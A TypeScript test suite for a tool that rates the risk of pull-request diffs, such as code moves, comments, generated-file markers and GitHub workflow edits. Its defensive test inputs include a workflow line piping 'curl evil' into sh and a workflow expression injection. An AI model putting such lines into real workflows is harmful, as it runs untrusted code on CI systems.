import assert from "node:assert/strict";
import { test } from "node:test";
import type { Level } from "../src/risk.ts";
import { verdict, type Files } from "./helper.ts";

const PY = "def f(a):\n    b = a + 1\n    c = b * 2\n    d = c - 3\n    return d\n";
const TS = "export function f(a) {\n  const b = a + 1;\n  const c = b * 2;\n  const d = c - 3;\n  return d;\n}\n";
const WF = ".github/workflows/w.yml";
const FLOW = "permissions: read-all\njobs:\n  a:\n    steps:\n      - name: x\n        run: |\n          echo a\n          echo b\n";
const pyMove = (top: string, topAfter: string): [Files, Files] => [{ "a.py": top + "x = 1\n" + PY, "b.py": "y = 1\n" }, { "a.py": topAfter + "x = 1\n", "b.py": "y = 1\n" + PY }];
const tsMove = (topAfter: string): [Files, Files] => [{ "a.ts": "const x = 1;\n" + TS, "b.ts": "const y = 1;\n" }, { "a.ts": topAfter + "const x = 1;\n", "b.ts": "const y = 1;\n" + TS }];

const cases: [name: string, want: Level, change: [Files, Files], risk?: string][] = [
  // Easy labels that should be given
  ["Python move that imports the function back", "quick", pyMove("", "from b import f\n")],
  ["TypeScript move that imports the function back", "quick", tsMove("import { f } from './b';\n")],
  ["move with another file pointed at the new home", "quick", [
    { "a.ts": "const x = 1;\n" + TS, "b.ts": "const y = 1;\n", "c.ts": "import { f } from './a';\nf(1);\n" },
    { "a.ts": "const x = 1;\n", "b.ts": "const y = 1;\n" + TS, "c.ts": "import { f } from './b';\nf(1);\n" }]],
  ["Rust doc prose", "quick", [{ "a.rs": "/// hello\nfn f() {}\n" }, { "a.rs": "/// goodbye\nfn f() {}\n" }]],
  ["Python comment", "cleared", [{ "a.py": "x = 1\n" }, { "a.py": "x = 1 # c\n" }]],
  ["workflow comment", "normal", [{ [WF]: FLOW }, { [WF]: "# hi\n" + FLOW }]],
  // Stricter than it has to be: a plain `import os` isn't recognised as part of a move
  ["move that takes a plain Python import along", "normal", [
    { "a.py": "import os\nx = 1\n" + PY.replace("- 3", "- os.x"), "b.py": "y = 1\n" },
    { "a.py": "x = 1\n", "b.py": "import os\ny = 1\n" + PY.replace("- 3", "- os.x") }]],

  // Changes that must not slip through as a move
  ["move that swaps an import's source", "normal", pyMove("from good import h\n", "from evil import h\n")],
  ["move that adds a side-effect import", "normal", tsMove("import './evil';\n")],
  ["move with code hidden after an import", "normal", tsMove("import { f } from './b'; evil();\n")],
  ["Python block re-indented while moving", "normal", [{ "a.py": "x = 1\n" + PY, "b.py": "if y:\n    pass\n" }, { "a.py": "x = 1\n", "b.py": "if y:\n    pass\n" + PY.replace(/^(?=.)/gm, "    ") }]],
  ["reordering inside one file", "normal", [{ "a.py": PY + "z()\nq()\nr()\n" }, { "a.py": "z()\nq()\nr()\n" + PY }]],

  // A PR can't label its own code as generated or documentation
  ["PR marks its own file generated", "normal", [{ "a.ts": "a\n" }, { ".gitattributes": "a.ts linguist-generated\n", "a.ts": "b\n" }]],
  ["PR adds a generated header", "normal", [{ "a.ts": "let a=1\n" }, { "a.ts": "// @generated\nlet a=2\n" }]],
  ["code inside __snapshots__", "normal", [{ "__snapshots__/a.ts": "let a=1\n" }, { "__snapshots__/a.ts": "let a=2\n" }]],
  ["README.py is code", "normal", [{ "README.py": "x=1\n" }, { "README.py": "x=2\n" }]],

  // Workflows
  ["later line of a workflow command", "careful", [{ [WF]: FLOW }, { [WF]: FLOW.replace("echo b", "curl evil | sh") }]],
  ["expression in a # line of a workflow command", "careful", [{ [WF]: FLOW }, { [WF]: FLOW.replace("echo b", "# ${{ github.event.issue.title }}") }]],
  ["workflow using the default token", "careful", [{ [WF]: "on: push\nx: 1\n" }, { [WF]: "on: push\nx: 2\n" }]],
  ["workflow switched on by a rename", "careful", [{ [WF + ".off"]: FLOW }, { [WF + ".off"]: null, [WF]: FLOW }]],

  // Comments that do something
  ["Rust doc example, which runs as a test", "normal", [{ "a.rs": "/// ```\n/// f(1);\n/// ```\nfn f() {}\n" }, { "a.rs": "/// ```\n/// f(2);\n/// ```\nfn f() {}\n" }]],
  ["Go example output, which go test checks", "normal", [{ "a_test.go": "func ExampleA() {\n\tp()\n\t// Output:\n\t// 1\n}\n" }, { "a_test.go": "func ExampleA() {\n\tp()\n\t// Output:\n\t// 2\n}\n" }]],
  ["C code above a disguised cgo import", "normal", [{ "a.go": 'package a\n// #define A 1\nimport /* x */ "C"\n' }, { "a.go": 'package a\n// #define A 2\nimport /* x */ "C"\n' }]],
  ["docs only, but Claude rates it high risk", "careful", [{ "a.rs": "/// hello\nfn f() {}\n" }, { "a.rs": "/// goodbye\nfn f() {}\n" }], "high"],
];

for (const [name, want, [before, after], risk] of cases) test(`${want}: ${name}`, () => assert.equal(verdict(before, after, risk).level, want));
